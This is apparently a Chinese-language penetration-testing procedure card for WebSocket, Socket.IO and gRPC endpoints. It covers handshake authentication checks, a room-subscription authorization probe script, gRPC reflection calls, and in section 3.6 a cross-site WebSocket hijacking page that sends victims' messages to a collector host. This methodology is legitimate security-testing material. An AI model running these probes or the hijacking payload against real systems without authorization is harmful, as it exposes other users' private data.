---
name: websocket-grpc
description: >-
  实时接口（WebSocket / Socket.IO / gRPC / gRPC-Web）工序卡。触发：响应 `101 Switching Protocols`；
  前端 JS 里有 `new WebSocket(`、`wss://`、`socket.io`、`EIO=4`、`sockjs`；端口 50051/9090 且
  `content-type: application/grpc`；出现 `grpc-status`、`application/grpc-web+proto`、`POST /pkg.Service/Method`；
  消息里有 `room`/`channel`/`topic`/`subscribe`/`join`。
  产出：握手到底要不要鉴权、能不能订到别人的房间、gRPC 反射能不能调内部方法，三条分开给结论。
group: http
chain_stage: ② 互联网资产权限·实时接口
absorbed:
  - websocket-pentest
  - websocket-security-testing
  - hunt-websocket
  - grpc-reflection-hunt
  - hunt-grpc
version: 1.0.0
---

# WebSocket 与 gRPC 实时接口

## 一、触发信号

- 响应 `101 Switching Protocols`，或头里有 `Upgrade: websocket` / `Sec-WebSocket-Accept`。
- 前端 bundle 命中：`new WebSocket(`、`wss://`、`/socket.io/?EIO=4`、`sockjs-node`、`/ws`、`/notify`、`/chat/ws`、`/hall/ws`、`/game/ws`。
- gRPC 指纹：`content-type: application/grpc`、`grpc-status`、`grpc-message`、强制 HTTP/2（ALPN `h2`）、帧以 `00 00 00 00 00` 开头；gRPC-Web/gateway 则是 `application/grpc-web+proto`、`POST /<pkg>.<Service>/<Method>` 带 JSON。
- 消息语义里有 `room`、`channel`、`topic`、`subscribe`、`join`、`uid`、`token`，且 ID 是自增或短 UUID；断线重连用 `?token=` 或 `Sec-WebSocket-Protocol` 带票（票可能进日志/Referer）。

## 二、判据（四档，三条线分开判）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `ws-grpc-confirmed` | 三选一：① WS 握手**无鉴权**（不带 Cookie/Token 拿到 101 且收到业务消息，不是心跳/公告）；② 低权 token 订到他人房间并收到**他人数据**（消息含他人 uid/手机号/订单），可重复；③ gRPC 反射列出 service 且能调用**无鉴权**的内部方法返回数据 | 端点 URL、握手原始头、订阅帧原文、他人字段样例、gRPC 方法全名与响应 |
| `ws-grpc-unverified` | 101 成功、能发能收，但只拿到自己的数据或 echo/心跳；gRPC 只回 `Unimplemented(12)`（仅证明传输存在） | 为什么不算越权 |
| `ws-grpc-hint` | 端点存在但 401；token 在 query/子协议里（可能从 Referer/日志泄露）；反射关闭但 gateway JSON 路径存在；房间 ID 不可枚举 | 卡在哪一环 |
| `false-positive` | 101 是公开广播（行情/公告，任何人本就该收到）；gRPC reflection 开着但所有方法都要认证；`Health/Check` 返回 `SERVING`（只证明存活）；Socket.IO 的 `40` 只是连接确认；WS 首帧先放行后才校验 token（后续业务全 401） | 排除原因（写明是哪一条） |

**硬门槛**：101 本身不算漏洞，必须落到「拿到他人数据」或「无票业务方法成功」。gRPC 上 `Unimplemented` 只证明传输；反射列出 service 是 L2 门票，能调通无票方法才是 `confirmed`。

## 三、命令

### 3.1 端点发现（从 JS 里掏，别猜）

```bash
export T=<TARGET>
curl -sS "https://$T/js/app.js" | grep -oE 'wss?://[^"'"'"' ]+|"[^"]*(/ws|/socket\.io|/notify|/chat|/hall|/rt)[^"]*"' | sort -u
for p in /ws /socket.io /notify /chat/ws /hall/ws /game/ws /rt /push /sockjs; do printf '%-14s ' "$p"; curl -sS -o /dev/null -m 6 -w '%{http_code} %{content_type}\n' "https://$T$p"; done
```

### 3.2 握手鉴权三发对照（无票 / 有票 / 坏票）

curl 不支持 `ws://` scheme，用 `https://` + Upgrade 头就能看到 101 或 401：

```bash
export T=<TARGET>; export EP=/ws
for tok in "" "<TOKEN>" "bad-token"; do printf '%-12s ' "[${tok:0:8}]"; curl -sS -i -o - --http1.1 -m 8 \
  -H "Connection: Upgrade" -H "Upgrade: websocket" -H "Sec-WebSocket-Version: 13" \
  -H "Sec-WebSocket-Key: $(openssl rand -base64 16)" -H "Origin: https://<COLLAB>" \
  ${tok:+-H "Cookie: session=$tok"} "https://$T$EP" 2>&1 | head -4 | tr -d '\r'; sleep 1; done
```

读法：无票也 101 → 大概率无鉴权（继续发业务帧验证）；有票 101、无票 401 → 鉴权正常，转 §3.5 房间越权。

### 3.3 连上并发业务帧（wscat / websocat）

```bash
npm i -g wscat
wscat -c "wss://<TARGET>/ws" -H "Cookie: session=<TOKEN>"
# 交互里发：{"action":"subscribe","room":"hall"} / {"action":"history","room":"<ROOM_ID>","limit":50}
printf '%s' '{"action":"subscribe","room":"hall"}' | websocat -n1 -H "Cookie: session=<TOKEN>" "wss://<TARGET>/ws"
```

### 3.4 Socket.IO 双通道（polling 与 websocket 鉴权常不一致）

```bash
export T=<TARGET>
curl -sS "https://$T/socket.io/?EIO=4&transport=polling" | head -c 200; echo
wscat -c "wss://$T/socket.io/?EIO=4&transport=websocket&sid=<SID>"   # 帧：42["subscribe",{"room":"hall"}] → 42["message",{...}]
```

### 3.5 房间/频道越权脚本（判据核心）

```python
#!/usr/bin/env python3
# ws_room.py <wss_url> <token> <room_json_list>
import asyncio, json, ssl, sys, websockets
URL, TOK, ROOMS = sys.argv[1], sys.argv[2], json.loads(sys.argv[3])
async def probe(room):
    hdr = {"Cookie": "session=" + TOK, "Origin": "https://<TARGET>"}
    async with websockets.connect(URL, extra_headers=hdr, ssl=ssl.create_default_context(), open_timeout=10) as ws:
        await ws.send(json.dumps({"action": "subscribe", "room": room}))
        got = []
        try:
            for _ in range(5): got.append(await asyncio.wait_for(ws.recv(), timeout=8))
        except asyncio.TimeoutError: pass
        print(room, "->", len(got), "msgs", (got[0][:180] if got else ""))
async def main():
    for r in ROOMS:
        try: await probe(r)
        except Exception as e: print(r, "ERR", e)
asyncio.run(main())
```

```bash
python3 ws_room.py "wss://<TARGET>/ws" "<LOW_PRIV_TOKEN>" '["1","2","1001","hall","admin","private-1"]'
```

判据：低权 token 在某房间收到含**别人 uid/手机号/订单号**的消息 → `confirmed`；只收到自己的或系统广播 → `unverified`。房间 ID 先从自己账号的 `/api/rooms`、历史消息、`localStorage` 收集，别盲爆（UUID 爆不出来还制造噪声）。

### 3.6 CSWSH（跨站 WebSocket 劫持：握手不校验 Origin）

```html
<script>
const ws = new WebSocket('wss://<TARGET>/ws');
ws.onopen = () => ws.send(JSON.stringify({action:'history', room:'<ROOM>', limit:50}));
ws.onmessage = e => fetch('https://<COLLAB>/x', {method:'POST', mode:'no-cors', body: JSON.stringify({len: String(e.data).length, data: String(e.data).slice(0, 50000)})});
</script>
```

判据：受害者访问该页后 collector 收到业务数据 → 握手不校验 Origin，`confirmed`（会话面）。若服务端拒非白名单 Origin，换成 `Origin: https://<TARGET>` 再试，确认是 Origin 校验而非 token。

### 3.7 gRPC：反射（`ServerReflectionInfo`）→ 描述 → 无票调用

```bash
export G=<TARGET>:50051
grpcurl -plaintext "$G" list                     # 反射开启才有输出
grpcurl -plaintext "$G" describe <pkg.Service>   # 拿方法名与消息结构
grpcurl -plaintext -d '{}' "$G" <pkg.Service>/<Method>
grpcurl -plaintext -H "authorization: Bearer <TOKEN>" -d '{}' "$G" <pkg.Service>/<Method>   # 带票对照
grpcurl -insecure -d '{}' "<TARGET>:443" list    # TLS 端口
while read -r s; do echo "$s => $(grpcurl -plaintext "<TARGET>:50051" list "$s" 2>&1 | head -1)"; done <services.txt   # 反射关时按清单试
```

gRPC 全是 404 时先查 HTTP/2 前置：`curl -sS -o /dev/null -w '%{http_code} %{http_version}\n' --http2-prior-knowledge "https://<TARGET>/"`，以及 `openssl s_client -alpn h2 -connect "<TARGET>:443" | grep ALPN`。

### 3.8 gRPC-Web / gateway JSON 转码（反射关着也能打）

```bash
export T=<TARGET>
curl -sS -X POST "https://$T/<pkg>.Service/<Method>" -H 'Content-Type: application/json' -H 'X-Grpc-Web: 1' -d '{}' | head -c 400; echo
# 二进制帧：首字节 0（未压缩）+ 4 字节大端长度 + protobuf
python3 -c "import struct,sys;m=b'';sys.stdout.buffer.write(b'\x00'+struct.pack('>I',len(m))+m)" > req.bin
curl -sS -X POST "https://<TARGET>/<pkg>.Service/<Method>" -H 'Content-Type: application/grpc-web+proto' --binary-data @req.bin | xxd | head -20
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| WS 无鉴权 + 业务消息 | 拉历史消息 → 数据面定级 | `api-data-exfil`、`idor-bola` |
| 房间越权拿到他人数据 | 定级 + 脱敏样本 | `api-data-exfil` |
| CSWSH 拿到会话数据 | 会话复用判定 | `session-token-lifecycle` |
| gRPC 无票内部方法 | 提方法与消息结构 → 全量调用 | `bfla-vertical` |
| 反射关但 gateway JSON 通 | 走 REST 面继续 | `bfla-vertical`、`idor-bola` |
| 只有 101 或 `Unimplemented` | 不升级，记 hint | `evidence-gate` |

## 五、常见假阴性（这几条最容易判成"没洞"）

1. **用 `ws://` scheme 打 curl**：curl 不支持 ws scheme，直接报错就以为端点不存在。要 `https://` + Upgrade 头，或用 wscat/websocat。
2. **不带 `Origin` 就测**：服务端缺 Origin 时可能直接拒，看起来像「要鉴权」，其实是 CSWSH 防护。补 `Origin: https://<TARGET>` 再测。
3. **只测 polling 不测 websocket**：Socket.IO 两条通道鉴权实现常常不一致，polling 要票不代表 websocket 也要。
4. **gRPC 用普通 curl 打**：没有 `--http2-prior-knowledge` 时 ALPN 协商成 h1，全部 404，误判「没有 gRPC」。
5. **反射关闭就判死**：反射关着但 grpc-gateway 的 `POST /pkg.Service/Method` JSON 路径照样能调。
6. **101 成功就判「无鉴权」**：很多实现首帧放行、收到订阅帧才校验 token。必须发一行业务帧再看。
7. **房间 ID 盲爆 / 把公共广播当越权**：UUID 爆不出来还触发风控，先从自己的响应里收集真实 ID；行情、公告、系统通知本就该所有人收到，判据要看到**他人私有字段**（uid/手机号/订单）。

## 六、清理与留痕

- 断开所有长连：`pkill -f websocat; pkill -f wscat`，`ss -tnp | grep <TARGET_IP>` 确认无残留；退出订阅的房间，不在公共频道发测试消息。
- gRPC 只调幂等方法（`Get*`/`List*`/`Describe`）；调用过写方法要还原并记录。
- collector 页面与 `ws_room.py` 输出落卷宗；他人数据只留脱敏摘要 + sha256。
- 报告字段：端点 URL / 握手是否需要票 / 订阅帧原文 / 收到的他人字段 / gRPC 方法全名与响应 / 是否已断开。
- 明确排除：`Rapid Reset`、GOAWAY/SETTINGS 洪泛、任何 HTTP/2 DoS——本卡不做，也不写进报告。

## 七、与相邻卡的分工

- `idor-bola`：WS/gRPC 拿到的是对象级越权数据时，定级口径归那张。
- `bfla-vertical`：gRPC 无票方法、后台方法能否算「管理权限」归那张。
- `jwt-abuse` / `session-token-lifecycle`：票在 query/子协议泄露后能否伪造、CSWSH 拿到的会话能否复用，归这两张。
- `api-docs-delta` / `http-smuggling`：接口契约测绘归 recon 侧、HTTP/2 协议层攻击归走私卡；本卡只做鉴权与越权判定、只读实时接口语义。
